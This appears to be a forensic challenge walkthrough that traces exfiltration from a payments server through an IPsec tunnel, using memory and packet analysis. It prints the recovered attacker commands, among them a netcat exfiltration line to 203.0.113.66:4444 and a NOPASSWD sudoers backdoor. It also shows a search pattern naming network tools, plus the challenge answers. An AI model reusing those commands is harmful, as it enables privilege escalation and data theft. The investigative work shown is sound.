# GhostTunnel

Norvik Financial's SOC caught an encrypted flow leaving **pay-api-03**, an internet-facing payments server, carried over a protocol the server has no business speaking. By the time responders reacted, the transfer was over. They grabbed a memory image and a packet capture before pulling the box offline.

The payload is encrypted and no keys for it are stored on disk. Prove what left the building.

You are given two artifacts:

- **`pay-api-03.mem`**: Memory image of the compromised Ubuntu server.
- **`norvik-egress.pcap`**: Network capture of the server's egress traffic during the incident.

**Q1:** The SOC flagged egress traffic that pay-api-03 has no reason to generate. Among the otherwise ordinary traffic, one flow uses an IP protocol that is neither TCP, UDP, nor ICMP. What is the IP protocol number of that flow?

```jsx
ip && ip.proto != 6 && ip.proto != 17 && ip.proto != 1
```

| Protocol | IP Protocol Number |
| --- | --- |
| ICMP | 1 |
| TCP | 6 |
| UDP | 17 |

![image.png](image.png)

Xem 1 packet: Mở phần Internet Protocol Version 4 → Tìm trường Protocol.

![image.png](image%201.png)

**Q2:** How many packets of that protocol were recorded in the capture?

![image.png](image%202.png)

**Q3:** Kernel version strings are shared by every host running the same package build. What is the unique build ID of the kernel binary running on pay-api-03?

```jsx
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.vmcoreinfo | Select-String 'BUILD'

Progress:  100.00               Stacking attempts finished
0x898102838000  BUILD-ID        b9829ea73789f000ed569201c859b14573984ef2
```

**Q4:** What KASLR offset was applied to the kernel image at boot?

```jsx
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.vmcoreinfo | Select-String 'KERNELOFFSET'

Progress:  100.00               Stacking attempts finished
0x898102838000  KERNELOFFSET    0x1c200000
```

| Thông tin | Giá trị điều tra |
| --- | --- |
| Kernel version | Xác định phiên bản kernel |
| Build ID | Xác định chính xác binary |
| KASLR offset | Xác định cách kernel được relocate trong memory |
| Process list | Xác định process đáng ngờ |
| Socket information | Truy vết kết nối mạng |
| Bash history | Tìm command attacker thực thi |

**Q5:** Minutes before the exfiltration, a sudoers drop-in file was created that grants the payapp service account passwordless root execution. What is the full path of this file?

```jsx
PS C:\Users\Administrator\Desktop\Start Here\Tools\Memory Analysis\volatility3> python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.pagecache.Files |
>> Select-String -Pattern 'sudoers|payapp'
Progress:  100.00               Stacking attempts finished
0x898115561800  /       8:4     652900  0x89816294f8a8  DIR     1       0       drwxr-x---      2026-08-11 07:32:12.840652 UTC  2026-08-11
07:32:12.903655 UTC     2026-08-11 07:32:12.903655 UTC  /home/payapp    4096
0x898115561800  /       8:4     669285  0x89816294cf08  REG     1       1       -rw-r--r--      2026-03-12 03:54:32.015511 UTC  2022-01-06
16:23:33.000000 UTC     2026-08-11 07:32:12.904655 UTC  /home/payapp/.bashrc    3771
0x898115561800  /       8:4     668947  0x89816294eac8  REG     1       1       -rw-r--r--      2026-03-12 03:54:32.015511 UTC  2022-01-06
16:23:33.000000 UTC     2026-08-11 07:32:12.903655 UTC  /home/payapp/.bash_logout       220
0x898115561800  /       8:4     654088  0x89816294c128  REG     1       1       -rw-r--r--      2026-03-12 03:54:32.015511 UTC  2022-01-06
16:23:33.000000 UTC     2026-08-11 07:32:12.902654 UTC  /home/payapp/.profile   807
0x898115561800  /       8:4     296522  0x89810ca64128  REG     127     126     -rw-r--r--      2026-08-11 07:04:37.983819 UTC  2023-01-16
12:36:33.000000 UTC     2026-03-12 03:48:19.105567 UTC  /usr/libexec/sudo/sudoers.so    516992
0x898115561800  /       8:4     558995  0x8981067ad3a8  REG     1       0       -rw-r--r--      2026-08-11 07:08:51.377710 UTC  2023-01-16
12:36:33.000000 UTC     2026-03-12 03:49:38.150461 UTC  /usr/share/man/man5/sudoers_timestamp.5.gz      3735
0x898115561800  /       8:4     558994  0x89810671c5c8  REG     12      0       -rw-r--r--      2026-08-11 07:08:51.369710 UTC  2023-01-16
12:36:33.000000 UTC     2026-03-12 03:49:38.146461 UTC  /usr/share/man/man5/sudoers.5.gz        46317
0x898115561800  /       8:4     557059  0x8981066d6188  REG     2       0       -rw-r--r--      2026-08-11 07:08:54.749779 UTC  2023-01-16
12:36:33.000000 UTC     2026-03-12 03:49:37.250446 UTC  /usr/share/man/man1/cvtsudoers.1.gz     5347
0x898115561800  /       8:4     260726  0x89810ca66ac8  DIR     1       0       drwxr-xr-x      2026-08-11 07:40:16.304665 UTC  2026-08-11
07:32:12.971657 UTC     2026-08-11 07:32:12.971657 UTC  /etc/sudoers.d  4096
0x898115561800  /       8:4     289596  0x89816293a188  REG     1       1       -r--r-----      2026-08-11 07:40:16.305665 UTC  2026-08-11
07:32:12.971657 UTC     2026-08-11 07:32:12.979657 UTC  /etc/sudoers.d/payapp   41
0x898115561800  /       8:4     263167  0x89810ca65ce8  REG     1       1       -r--r-----      2026-08-11 07:04:38.076821 UTC  2022-02-08
08:35:40.000000 UTC     2026-03-12 03:46:15.460924 UTC  /etc/sudoers.d/README   1096
0x898115561800  /       8:4     260829  0x89810ca645c8  REG     1       1       -r--r-----      2026-08-11 07:04:38.052821 UTC  2022-02-08
08:41:40.000000 UTC     2026-03-12 03:46:14.480825 UTC  /etc/sudoers    1671
```

**Đường dẫn đầy đủ của file sudoers drop-in là:**
`/etc/sudoers.d/payapp`

**Dòng quan trọng trong output:**

> `REG  1  1  -r--r-----  ...  /etc/sudoers.d/payapp  41`
> 

| Thuộc tính | Giá trị |
| --- | --- |
| File type | REG (regular file) |
| Permissions | -r--r----- |
| Full path | /etc/sudoers.d/payapp |
| File size | 41 bytes |
| Inode | 289596 |

Đây là file nằm trong `/etc/sudoers.d/`, thư mục chứa các cấu hình sudoers bổ sung.

Kiểm tra nội dung file để xác nhận quyền passwordless root:

```bash
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.pagecache.InodePages --find '/etc/sudoers.d/payapp' --dump

Volatility 3 Framework 2.28.2
Progress:  100.00               Stacking attempts finished
PageVAddr       PagePAddr       MappingAddr     Index   DumpSafe        Flags   Output File

0xf207c095a340  0x2568d000      0x89816293a300  0       True    large_rmappable,lru,private,referenced,reported,uptodate,workingset,__NR_PAGEFLAGS      inode_0x89816293a188.dmp
```

```jsx
Get-Content .\inode_0x89816293a188.dmp -Raw

payapp ALL=(root) NOPASSWD: /usr/bin/env
```

**Q6:** The host holds two ESP security associations that form a single hand-built tunnel with the attacker. What are the outbound SPI, the inbound SPI, and the reqid that binds them together?

Linux IPsec duy trì hai Security Associations cho một tunnel hai chiều:

![Screenshot 2026-11-29 144216.png](Screenshot_2026-11-29_144216.png)

```jsx
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.ip.Addr

Volatility 3 Framework 2.28.2
Progress:  100.00               Stacking attempts finished
NetNS   Index   Interface       MAC     Promiscuous     IP      Prefix  Scope Type      State

4026531840      1       lo      00:00:00:00:00:00       False   127.0.0.1       8       host    UNKNOWN
4026531840      1       lo      00:00:00:00:00:00       False   ::1     128     host    UNKNOWN
4026531840      2       ens33   00:0c:29:36:06:e4       True    203.0.113.10    24      global  UP
4026531840      2       ens33   00:0c:29:36:06:e4       True    fe80::cb9a:2ecd:540c:8f82       64      link    UP
4026532641      1       lo      00:00:00:00:00:00       False   127.0.0.1       8       host    UNKNOWN
4026532641      1       lo      00:00:00:00:00:00       False   ::1     128     host    UNKNOWN
4026532701      1       lo      00:00:00:00:00:00       False   127.0.0.1       8       host    UNKNOWN
4026532701      1       lo      00:00:00:00:00:00       False   ::1     128     host    UNKNOWN
```

→ 4026531840  2  ens33  00:0c:29:36:06:e4  True  203.0.113.10  24  global  UP

- `ens33`: Network interface của máy chủ.
- `203.0.113.10/24`: Địa chỉ IPv4 của interface.
- `UP`: Interface đang hoạt động.
- `Promiscuous=True`: Interface đang bật promiscuous mode.

![image.png](image%203.png)

→ Xác định được chiều ESP:

| Frame | Source → Destination | SPI | Chiều |
| --- | --- | --- | --- |
| 1711 | `.10 → .66` | `0xbee395c6` | Outbound |
| 1712 | `.66 → .10` | `0x30d8d4c4` | Inbound |
| 1713 | `.10 → .66` | `0xbee395c6` | Outbound |
| 1714–1716 | `.10 → .66` | `0xbee395c6` | Outbound |

```jsx
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.bash |
>> Select-String -Pattern 'xfrm|reqid|spi|bee395c6|30d8d4c4'
Progress:  100.00               Stacking attempts finished
5612    bash    2026-08-11 07:29:15.000000 UTC  ip xfrm state flush 2>/dev/null
5612    bash    2026-08-11 07:29:15.000000 UTC  ip xfrm policy flush 2>/dev/null
```

**Kiểm tra toàn bộ command history của PID 5612**

```jsx
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.bash | Select-String '5612\s+bash'

Progress:  100.00               Stacking attempts finished
5612    bash    2026-08-11 07:26:44.000000 UTC  uname -r
5612    bash    2026-08-11 07:29:15.000000 UTC  ip xfrm state flush 2>/dev/null
5612    bash    2026-08-11 07:29:15.000000 UTC  ip xfrm policy flush 2>/dev/null
5612    bash    2026-08-11 07:29:26.000000 UTC  ip link set ens33 up
5612    bash    2026-08-11 07:29:26.000000 UTC  ip addr flush dev ens33
5612    bash    2026-08-11 07:32:12.000000 UTC  chmod 440 /etc/sudoers.d/payapp
5612    bash    2026-08-11 07:38:30.000000 UTC  tcpdump
5612    bash    2026-08-11 07:39:39.000000 UTC  wc -l /dev/shm/cust_export.csv
5612    bash    2026-08-11 07:39:50.000000 UTC  tcpdump -ni ens33 -w /root/norvik-egress.pcap host 203.0.113.66 &
```

| Thời gian (UTC) | Command | Ý nghĩa |
| --- | --- | --- |
| 07:26:44 | `uname -r` | Kiểm tra kernel version |
| 07:29:15 | `ip xfrm state flush` | Xóa IPsec Security Associations |
| 07:29:15 | `ip xfrm policy flush` | Xóa IPsec Security Policies |
| 07:29:26 | `ip link set ens33 up` | Bật network interface |
| 07:29:26 | `ip addr flush dev ens33` | Xóa các IP address trên interface |
| 07:32:12 | `chmod 440 /etc/sudoers.d/payapp` | Thiết lập quyền file sudoers |
| 07:38:30 | `tcpdump` | Khởi chạy tcpdump |
| 07:39:39 | `wc -l /dev/shm/cust_export.csv` | Kiểm tra số dòng dữ liệu thu thập |
| 07:39:50 | `tcpdump ... host 203.0.113.66` | Bắt traffic liên quan đến attacker |

Trích xuất hai Security Associations:

```jsx
python .\vol.py -p .\XFRM-Inspector\src -f '..\..\..\Artifacts\pay-api-03.mem' linux.xfrm.XfrmState --ip-style

Volatility 3 Framework 2.28.2
Progress:  100.00               Stacking attempts finished
ip xfrm state

=== Network Namespace: 4026531840 ===

src 203.0.113.66 dst 203.0.113.10
        proto esp spi 0x30d8d4c4 reqid 1 mode tunnel
        replay-window 0
        auth-trunc hmac(sha256) 0xd8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e 128
        enc cbc(aes) 0xd162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b
        anti-replay context: seq 0x0, oseq 0x0, bitmap 0x00000000
src 203.0.113.10 dst 203.0.113.66
        proto esp spi 0xbee395c6 reqid 1 mode tunnel
        replay-window 0
        auth-trunc hmac(sha256) 0xd8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e 128
        enc cbc(aes) 0xd162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b
        anti-replay context: seq 0x0, oseq 0xb, bitmap 0x00000000

=== Network Namespace: 4026532641 ===

=== Network Namespace: 4026532701 ===
```

Trong Network Namespace `4026531840`, có hai SA:

**SA thứ nhất:**

```
src 203.0.113.66 dst 203.0.113.10
proto esp spi 0x30d8d4c4 reqid 1 mode tunnel
```

- Source: Attacker (`203.0.113.66`)
- Destination: pay-api-03 (`203.0.113.10`)
- Đây là **Inbound SA**.
- SPI: `0x30d8d4c4`
- reqid: `1`

**SA thứ hai:**

```
src 203.0.113.10 dst 203.0.113.66
proto esp spi 0xbee395c6 reqid 1 mode tunnel
```

- Source: pay-api-03 (`203.0.113.10`)
- Destination: Attacker (`203.0.113.66`)
- Đây là **Outbound SA**.
- SPI: `0xbee395c6`
- reqid: `1`

→ 0xbee395c6, 0x30d8d4c4, 1

**Q7:** What is the kernel virtual address of the outbound (pay-api-03 to attacker) security association's xfrm_state structure, as reported by XFRM Inspector?

```jsx
python .\vol.py -p .\XFRM-Inspector\src -f '..\..\..\Artifacts\pay-api-03.mem' linux.xfrm.XfrmState --netns-inum 4026531840

Volatility 3 Framework 2.28.2
Progress:  100.00               Stacking attempts finished
Offset  NetNS   Proto   SPI     Src     Dst     Mode    EncAlgo EncKey  AuthAlgo        AuthKey

0x8981128ea400  4026531840      ESP     0x30d8d4c4      203.0.113.66    203.0.113.10    tunnel  cbc(aes)        d162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b        hmac(sha256)    d8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e
0x8981128eaa00  4026531840      ESP     0xbee395c6      203.0.113.10    203.0.113.66    tunnel  cbc(aes)        d162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b        hmac(sha256)    d8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e
```

→ 0x8981128eaa00

**Q8:** According to the outbound security association's own sequence counter, how many ESP packets did the host send through the tunnel? (Answer in decimal)

```jsx
anti-replay context: seq 0x0, oseq 0xb, bitmap 0x00000000
```

`oseq` là outgoing sequence counter của Security Association.

0xb = 11_10

**Q9:** Assume no matching symbol table is available for this kernel. Using a symbol-independent scan of raw memory, recover the tunnel's ESP encryption key. (Format: lowercase hex, no 0x prefix)

```jsx
python .\vol.py -p .\XFRM-Inspector\src -f '..\..\..\Artifacts\pay-api-03.mem' linux.xfrm_nosymbols.XfrmStateNoSymbols --json-output > .\xfrm_nosymbols.json
Get-Content .\xfrm_nosymbols.json
```

```json
{
  "plugin": "linux.xfrm_nosymbols.XfrmStateNoSymbols",
  "timestamp": "2026-11-29T08:25:10.918678",
  "symbol_less": true,
  "kernel_version_hint": "6.8",
  "states": [
    {
      "offset": "0x29128f4",
      "protocol": "ESP?",
      "spi": "residual",
      "src_addr": "?",
      "dst_addr": "?",
      "mode": "?",
      "authentication": {
        "algorithm": "hmac(sha256)",
        "key_len_bits": 256,
        "key_hex": "5df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e6c001400"
      }
    },
    {
      "offset": "0x291295c",
      "protocol": "ESP?",
      "spi": "residual",
      "src_addr": "?",
      "dst_addr": "?",
      "mode": "?",
      "authentication": {
        "algorithm": "hmac(sha256)",
        "key_len_bits": 256,
        "key_hex": "d8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e"
      }
    },
    {
      "offset": "0x29129c8",
      "protocol": "ESP?",
      "spi": "residual",
      "src_addr": "?",
      "dst_addr": "?",
      "mode": "?",
      "encryption": {
        "algorithm": "cbc(aes)",
        "type": "ealg",
        "key_len_bits": 256,
        "key_hex": "d162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b"
      }
    }
  ]
}
```

→ d162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b

**Q10:** This tunnel's ESP association holds two keys: one for confidentiality and one for integrity. What is the ESP authentication key of the tunnel?

**Đối chiếu với kết quả `XfrmState` trước đó:**

```
auth-trunc hmac(sha256)
0xd8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e 128
```

**Key thứ hai** khớp chính xác với authentication key của hai SA thuộc tunnel:

- **Outbound SPI:** `0xbee395c6`
- **Inbound SPI:** `0x30d8d4c4`
- **Shared reqid:** `1`

**Key thứ nhất** (`5df3...`) được plugin phân loại là `residual`, không có SPI, source hoặc destination để liên kết với tunnel đang điều tra.

→ d8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e

**Q11:** What is the PID of the process that sent the staged data to the attacker?

**Liệt kê process arguments:**

```jsx
python .\vol.py -f '..\..\..\Artifacts\pay-api-03.mem' linux.psaux
```

```jsx
Select-String -Path .\psaux.txt -Pattern 'cust_export|203\.0\.113\.66|/dev/shm|curl|wget|nc|ncat|socat|python|openssl|scp|rsync|rclone|http'

psaux.txt:169:729       1       systemd-timesyn /lib/systemd/systemd-timesyncd
psaux.txt:180:786       1       irqbalance      /usr/sbin/irqbalance --foreground
psaux.txt:181:787       1       networkd-dispat /usr/bin/python3 /usr/bin/networkd-dispatcher --run-startup-triggers
psaux.txt:193:925       1       unattended-upgr /usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown
--wait-for-signal
psaux.txt:223:1759      1730    at-spi-bus-laun /usr/libexec/at-spi-bus-launcher --launch-immediately
psaux.txt:295:5998      5612    tcpdump tcpdump -ni ens33 -w /root/norvik-egress.pcap host 203.0.113.66
psaux.txt:302:6033      6008    nc      nc 203.0.113.66 4444
```

→ 6033

**Q12:** What is the command line of that process, as recorded in its process arguments?

→ nc 203.0.113.66 4444

**Q13:** What is the full path of the directory where the dataset was staged before exfiltration?

Trước đó trong Bash history của PID 5612, có dòng:

```jsx
wc -l /dev/shm/cust_export.csv
```

Lệnh này cho thấy attacker đã kiểm tra số dòng trong file `cust_export.csv` tại `/dev/shm`.

Điều đó phù hợp với hành vi kiểm tra dữ liệu sau khi thu thập và trước khi exfiltrate.

→ /dev/shm

**Q14:** Decrypt the ESP traffic in the capture using the keys recovered from memory and reconstruct the exfiltrated file. What is the card number (PAN) of the customer with id 10? (Digits only)

Cần phục hồi payload sau khi giải mã ESP, rồi xác định bản ghi `customer_id = 10` trong file CSV. Ta đã có SPI và hai key từ memory; bước tiếp theo là đưa đúng SA vào Wireshark, kiểm tra giải mã thành công, rồi tái lắp TCP stream để lấy file.

XFRM-Inspector có tùy chọn `--wireshark` để xuất các SA theo đúng định dạng Wireshark có thể import. 

```jsx
python .\vol.py -p .\XFRM-Inspector\src `
-f '..\..\..\Artifacts\pay-api-03.mem' `
linux.xfrm.XfrmState `
--netns-inum 4026531840 `
--wireshark |
Set-Content -Encoding ascii .\esp_keys.txt
```

```jsx
Get-Content .\esp_keys.txt

Volatility 3 Framework 2.28.2
Wireshark ESP SA
# ESP Decryption Keys for Wireshark
# Import via Edit -> Preferences -> Protocols -> ESP -> ESP SAs
# Format: "esp","<src>","<dst>","<spi>","<enc_algo>","<enc_key>","<auth_algo>","<auth_key>"

"esp","203.0.113.66","203.0.113.10","0x30d8d4c4","AES-CBC [RFC3602]","0xd162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b","HMAC-SHA-256-128 [RFC4868]","0xd8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e"
"esp","203.0.113.10","203.0.113.66","0xbee395c6","AES-CBC [RFC3602]","0xd162f0c2385b6ed58ee55e3c6f37399ba8290fced3c36c1dd82a8d8178bb0d2b","HMAC-SHA-256-128 [RFC4868]","0xd8e116475df3c2cc764f3e0ce60d1f416b0c27a3ca8fb854ccee04a4e927ea1e"
```

**Import SA vào Wireshark:**

![image.png](image%204.png)

![image.png](image%205.png)

```jsx
ip.src == 203.0.113.10 &&
ip.dst == 203.0.113.66 &&
tcp.dstport == 4444
```

![image.png](image%206.png)

Follow TCP Stream:

![image.png](image%207.png)

→ 4111000000000010\

# Tổng quan Attack Chain:

1. Environment reconnaissance
    
    Attacker kiểm tra kernel và môi trường máy chủ.
    
2. Network and XFRM manipulation
    
    Flush XFRM state/policy và thay đổi cấu hình network interface.
    
3. Privilege escalation preparation
    
    Tạo sudoers drop-in cho payapp, cho phép thực thi /usr/bin/env với quyền root không cần mật khẩu.
    
4. Tunnel establishment
    
    Hai ESP Security Associations được thiết lập giữa máy chủ và attacker, sử dụng chung reqid 1.
    
5. Data collection and staging
    
    Dữ liệu thanh toán được tập kết vào /dev/shm/cust_export.csv.
    
6. Data exfiltration
    
    Netcat PID 6033 kết nối đến 203.0.113.66:4444, truyền dữ liệu thông qua ESP tunnel.
    
7. Data recovery and proof
    
    SOC sử dụng key trích xuất từ memory để giải mã PCAP, tái dựng CSV và xác định PAN của customer ID 10.